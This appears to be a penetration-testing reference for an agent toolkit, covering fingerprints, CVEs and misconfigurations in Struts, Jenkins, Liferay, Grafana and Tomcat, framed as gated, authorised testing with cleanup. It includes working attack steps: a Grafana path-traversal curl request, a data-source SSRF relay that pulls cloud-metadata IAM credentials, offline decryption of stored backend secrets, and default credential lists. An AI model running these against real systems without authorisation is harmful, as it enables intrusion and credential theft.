# Known Web Products — Struts, Jenkins, Liferay, Grafana, Tomcat

Same per-product order as `known-products-cms-commerce` (fingerprint, version, advisory via cve helper, misconfig classes, n-day proof); read its header for the procedure and completion criterion. The evidence-and-cleanup section at the end applies to all known-products references.

Companion references: `skill_ref('web-config', 'known-products-cms-commerce')`, `skill_ref('web-config', 'known-products-collab-enterprise')`.

## Apache Struts (OGNL)

| Fingerprint | Detail |
|---|---|
| Paths | URL suffix `.action`/`.do`/`.jsp` with `struts-*` JSESSIONID, `/struts/` static (`/struts/utils.js`, `/static/`), `/struts/webconsole.html` (devMode), `/struts2-showcase/`, error pages "There is no Action mapped for namespace" (exact Struts 2 string) |
| Version | Rarely exposed. Look at error stack traces, `/WEB-INF/lib/struts2-core-<ver>.jar` leaks, and the operator SBOM. A jar name is the best evidence |

**Classes** (all KEV except where noted): CVE-2017-5638 (Content-Type OGNL, Jakarta multipart), CVE-2018-11776 (namespace/result OGNL), CVE-2020-17530 (forced double OGNL evaluation in tag attributes), CVE-2023-50164 (file upload parameter path traversal; *not KEV*; affects 2.0.0 to 2.3.37 EOL, 2.5.0 to 2.5.32, 6.0.0 to 6.3.0; S2-066). Map the exact version to the S2-0xx bulletin through the helper. Harmless marker (gated, arithmetic only): evaluate a multiplication of two random integers and look for the product in the response; never `Runtime`/`ProcessBuilder`. Negative control: the same request with a literal string returns it unevaluated; WAF 403 means blocked, not patched.

## Jenkins

Fingerprint: `X-Jenkins: <ver>` response header on any page (also `X-Jenkins-Session`, `/login` title "Sign in [Jenkins]"), `/whoAmI/`, `/api/json` (anonymous read), `/computer/`, `/script` (script console, auth required), `/asynchPeople/`, inbound-agent port `X-Jenkins-CLI-Port`/`X-Instance-Identity`. Version from `X-Jenkins`: high confidence. CVE-2024-23897 (CLI arbitrary file read, KEV, affects up to 2.441 and LTS up to 2.426.2). Everything beyond the fingerprint (anonymous `/script`, credential decryption, Shared Library poisoning, CLI read): `skill_ref('cicd-methodology', 'jenkins')`.

## Liferay Portal

| Fingerprint | Detail |
|---|---|
| Paths | `/c/portal/login`, `/web/guest`, `/api/jsonws` (JSON web-service explorer), `/api/axis`, `/o/api` (headless/Swagger index), `/group/control_panel` |
| Version | Older builds send `Liferay-Portal: Liferay Community Edition Portal x.y.z GA<n> (<codename> / Build <n> / <date>)`; newer builds omit it, then use `/api/jsonws` `/portal/get-build-number` (`GET /api/jsonws/portal/get-build-number`, anonymous when JSONWS is open) |

**Classes**: CVE-2020-7961 (unauthenticated JSONWS deserialization RCE, KEV; ranges per the Liferay advisory (verify); the GA/build-number maps through the Liferay release notes). Check: `GET /api/jsonws` reachable anonymously plus a build number inside the affected span. Proof beyond version is gated (deserialization is code execution). Misconfigs: JSONWS and Axis exposed to the internet, default `test@liferay.com`/`test` on dev instances (credential guess, gate), open self-registration.

## Grafana

| Fingerprint | Detail |
|---|---|
| Paths | `/login`, `/api/health` (`commit`, `database`; the `version` key is present on many builds, absent when hidden), `/public/build/`, `/api/frontend/settings`, `/metrics` |
| Version | `/api/health`; the `window.grafanaBootData` blob (`buildInfo.version`) in the HTML of `/login`; footer; asset hashes |

**Classes**: CVE-2021-43798 (unauthenticated plugin-route path traversal, KEV; 8.0.0-beta1 to 8.3.0, fixed in 8.0.7, 8.1.8, 8.2.7, 8.3.1). Harmless proof (gated since it reads a file): `curl --path-as-is URL/public/plugins/alertlist/../../../../../../../../etc/hostname` (needs a plugin id that is installed; `alertlist` is bundled); read only `/etc/hostname`, never `grafana.ini`, `grafana.db` or `/etc/passwd` dumps. Negative control: patched builds return 400/404 (and the dot segments must reach the server: `--path-as-is`). CVE-2024-9264 (authenticated SQL Expressions command execution/file read, *not KEV*, 11.0.x to 11.2.x range, *confirm*; requires a viewer account and the DuckDB binary). CVE-2025-4123 (client-side path traversal and open redirect; *not KEV*; fixed range per Grafana advisory: take from the helper).
Misconfigs: `admin:admin` default (credential guess: gate; Grafana forces a change but often skipped), anonymous org role `Admin`/`Editor` (`/api/frontend/settings` `anonymousEnabled`), `/api/datasources` leaking connection settings, Prometheus `/metrics` open, public dashboards and snapshots (`/dashboard/snapshot/`), service-account tokens in repos. Snapshot key handling has its own auth-bypass advisories (CVE-2021-39226 on older builds; CVE-2024-1313 cross-org snapshot deletion): walk snapshot IDs only on an authorised instance and check the build against the helper.

**Pivot after access — data-source proxy SSRF.** In Grafana OSS the URL validator performs no check, and `data_source_proxy_whitelist` is empty by default (an empty list permits any target). A proxy request resolves its path relative to the *base URL configured on the selected data source*, meaning any chosen internal target requires a data source (new or edited) whose URL names that target (Editor/Admin, or `datasources:create`/`:write`; a state change, gate it and remove the fixture). Then `/api/datasources/proxy/<id>/<path>` makes the server-side request and hands back the whole response body:

```bash
# Step 1 (state-change): create a data source pointing at the target base URL
curl -s -X POST "https://<grafana>/api/datasources" -H "Content-Type: application/json" -H "Authorization: Bearer $GRAFANA_TOKEN" \
  -d '{"name":"mx-probe","type":"prometheus","access":"proxy","url":"http://169.254.169.254"}'
# Step 2: relay through that data-source id (the path is appended to its base URL)
curl -s "https://<grafana>/api/datasources/proxy/<id>/latest/meta-data/iam/security-credentials/<role>"
# GCP metadata needs the Metadata-Flavor: Google header, configured as a custom httpHeader on the data source
# and the base URL http://metadata.google.internal; then /computeMetadata/v1/instance/service-accounts/default/token
```

Taking an existing Prometheus data-source id and tacking `/latest/meta-data/...` onto it only reaches Prometheus, never the metadata endpoint — that is not SSRF. The alerting contact-point webhook URL is an independent outbound-request vector, as are plugin SSRFs (Infinity CVE-2025-8341); the Image Renderer fetches dashboard/panel render routes rather than an arbitrary `?url=`, so its SSRF needs the CVE-2025-4123 chain, not a direct URL parameter. Treat SSRF as lower priority if the target runs Grafana Enterprise, which enforces a real URL validator, or OSS that configures `data_source_proxy_whitelist`, and when the reachable endpoint is localhost-only behind an authenticating proxy.

**Credential harvest.** With an authenticated admin session: `GET /api/datasources` and `GET /api/admin/settings` enumerate backend hosts, ports, DB/users, SMTP, LDAP bind and OAuth settings (the API does not echo backend passwords stored in `secureJsonData`). Two routes get the backend credentials without plaintext: query each backend *through* the data-source proxy, or read the `secure_json_data` rows from `/var/lib/grafana/grafana.db` together with the `secret_key` from `grafana.ini`/`defaults.ini` and decrypt offline. Every backend credential — MySQL, Postgres, Elasticsearch, plus CloudWatch/Azure keys — opens a fresh pivot; file reads follow the same disposal rule as CVE-2021-43798 (minimal file, never a `grafana.db` dump). In the builds named by Grafana's CVE-2026-15815 advisory, plugin packages get unpacked ahead of signature checking: review the installed plugin and Grafana build against that advisory before treating a signature failure as containment. Inventory `mcp-grafana` separately: trace `grafana_api_request` and the `X-Grafana-URL` header into destination selection; refusing token forwarding does not prevent SSRF (CVE-2026-19516).

Prometheus, Alertmanager and Loki/Tempo/Jaeger checks beside Grafana are in `skill_ref('internal-methodology', 'infra-high-value')` (Observability stack).

## Apache Tomcat (manager, AJP)

| Fingerprint | Detail |
|---|---|
| Paths | `/` default page or 404 page with "Apache Tomcat/<ver>" (removed by `ServerInfo` hardening), `/docs/`, `/manager/html` (401 with realm `Tomcat Manager Application`), `/host-manager/html`, `/examples/` (servlets/JSP samples), `/manager/status` |
| Version | 404/error page footer; `/docs/RELEASE-NOTES.txt` or `/RELEASE-NOTES.txt`; `Server` header usually only `Apache-Coyote/1.1`; AJP banner via nmap |
| Ports | 8080/8443 HTTP(S), 8009 AJP, 8005 shutdown |

Scanners: `nmap -p 8009 --script ajp-headers,ajp-methods,ajp-request <host>` (NSE scripts shipped with nmap; `ajp-request` fetches a path via AJP). Confirm script availability with `nmap --script-help "*ajp*"` first.

**Ghostcat**: CVE-2020-1938 (AJP request attribute file read/inclusion, KEV; Tomcat 9.0.0.M1 to 9.0.30, 8.5.0 to 8.5.50, 7.0.0 to 7.0.99; fixed 9.0.31, 8.5.51, 7.0.100). Prerequisite: AJP connector reachable (port 8009 open from the tester) and the version in range. The AJP secret (`secretRequired`) default in fixed lines means a reachable AJP port is not by itself a finding on patched builds. Proof beyond port+version: read `/WEB-INF/web.xml` through an AJP client (gated, file read), never other files. Negative control: patched/secret-protected AJP rejects the request.
- **CVE-2025-24813** (partial PUT, KEV; affects 9.0.0.M1 to 9.0.98, 10.1.0-M1 to 10.1.34, 11.0.0-M1 to 11.0.2; needs the DefaultServlet write enabled (verify)). Check: version plus `readonly=false` configuration from the operator; an HTTP `PUT` is state-change, gate it.
- **CVE-2017-12615** (JSP upload via PUT on Windows, KEV): same gate.

**Misconfig classes**: Manager/Host-Manager reachable from the internet (finding without any login: exposure), default/weak credentials (`tomcat:tomcat`, `admin:admin`, `tomcat:s3cret`, `admin:tomcat`) = credential guessing (gate, lockout/rate check, owned list only, 1–3 attempts rather than a spray). Authenticated WAR deployment (`PUT /manager/text/deploy?path=/x`) is code execution: gate, owned target, use a harmless-marker WAR and undeploy it (`/manager/text/undeploy?path=/x`) as cleanup. `/examples/` and `/docs/` left in place, directory listings, stack traces with versions, `/manager/status` disclosure, `CATALINA_BASE/conf/tomcat-users.xml` in backups.

## Evidence and cleanup (all products)

Evidence: the exact request (secrets redacted), the response headers/snippet that show the version or marker, the advisory URL and the helper's CVE fact. Cleanup: remove anything you created (test account, WAR, uploaded marker); a state-changing proof with no cleanup is not complete. Credentials, keys, tokens and DB dumps seen along the way go to the loot store, not the report body.

Related: `skill_ref('web-config', 'files-admin')` (backups, admin discovery), `skill_ref('web-config', 'framework-debug-python-ndays')` (framework n-days), `skill_ref('web-methodology', 'effect-proofs')`.
